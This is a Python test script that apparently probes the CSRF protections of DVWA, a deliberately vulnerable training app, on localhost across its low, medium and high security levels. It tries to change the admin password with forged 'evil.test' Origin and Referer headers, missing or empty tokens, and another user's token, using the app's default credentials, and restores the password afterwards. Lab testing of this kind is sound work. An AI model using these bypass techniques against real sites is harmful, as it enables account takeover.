import re
import requests

APP = "http://localhost:8080"
CSRF = "/vulnerabilities/csrf/"
USER, PW, NEW_PW = "admin", "password", "Replay#12345"
BOB, BOB_PW = "gordonb", "abc123"
TOKEN_RE = re.compile(r"name=['\"]user_token['\"]\s+value=['\"]([^'\"]+)['\"]")
LEVEL_RE = re.compile(r"security level[^a-z]{0,40}?(?:<[^>]*>\s*)*(low|medium|high|impossible)", re.I)
SAME = {"Referer": APP + CSRF}
EVIL = {"Referer": "http://evil.test/attack.html", "Origin": "http://evil.test"}

def login(user, pw):
    s = requests.Session()                      # no manual cookies this time
    page = s.get(APP + "/login.php")
    m = TOKEN_RE.search(page.text)
    r = s.post(APP + "/login.php", allow_redirects=True,
               data={"username": user, "password": pw, "Login": "Login",
                     "user_token": m.group(1) if m else ""})
    return s, ("logout.php" in r.text)

def current_level(s):
    html = s.get(APP + "/security.php").text
    m = LEVEL_RE.search(html)
    return m.group(1).lower() if m else "unknown"

def set_level(s, level):
    page = s.get(APP + "/security.php")
    m = TOKEN_RE.search(page.text)
    s.post(APP + "/security.php", allow_redirects=True,
           data={"security": level, "seclev_submit": "Submit",
                 "user_token": m.group(1) if m else ""})
    return current_level(s)

def token_of(s):
    m = TOKEN_RE.search(s.get(APP + CSRF).text)
    return m.group(1) if m else None

def password_is(pw):
    return login(USER, pw)[1]

def restore():
    if password_is(PW):
        return True
    s, ok = login(USER, NEW_PW)
    if ok:
        set_level(s, "low")
        s.get(APP + CSRF, allow_redirects=False, headers=SAME,
              params={"password_new": PW, "password_conf": PW, "Change": "Change"})
    return password_is(PW)

def attempt(level, headers, token_mode):
    s, ok = login(USER, PW)
    if not ok:
        return "login failed"
    if set_level(s, level) != level:
        return "LEVEL NOT APPLIED"
    params = {"password_new": NEW_PW, "password_conf": NEW_PW, "Change": "Change"}
    if token_mode == "fresh":
        params["user_token"] = token_of(s) or ""
    elif token_mode == "empty":
        params["user_token"] = ""
    elif token_mode == "bob":
        b, bok = login(BOB, BOB_PW)
        if not bok:
            return "bob login failed"
        set_level(b, level)
        params["user_token"] = token_of(b) or ""
    s.get(APP + CSRF, params=params, headers=headers, allow_redirects=False)
    changed = password_is(NEW_PW)
    restore()
    return changed

try:
    restore()
    for level in ("low", "medium", "high"):
        s, _ = login(USER, PW)
        applied = set_level(s, level)
        has_token = token_of(s) is not None
        print(f"\n=== wanted level: {level} | level the page reports: {applied} | "
              f"anti-CSRF token on the form: {has_token}")
        if applied != level:
            print("  LEVEL NOT APPLIED - skipping this level (results would be meaningless)")
            continue
        tests = [("control (same Referer, fresh token if any)", SAME, "fresh"),
                 ("foreign Origin + Referer", EVIL, "fresh"),
                 ("no Referer", {}, "fresh")]
        if has_token:
            tests += [("no token field at all", SAME, "none"),
                      ("empty token", SAME, "empty"),
                      ("Bob's token on Alice's request", SAME, "bob")]
        for label, headers, mode in tests:
            print(f"  {label:44s} password changed: {attempt(level, headers, mode)}")
finally:
    print("\nPassword restored:", restore())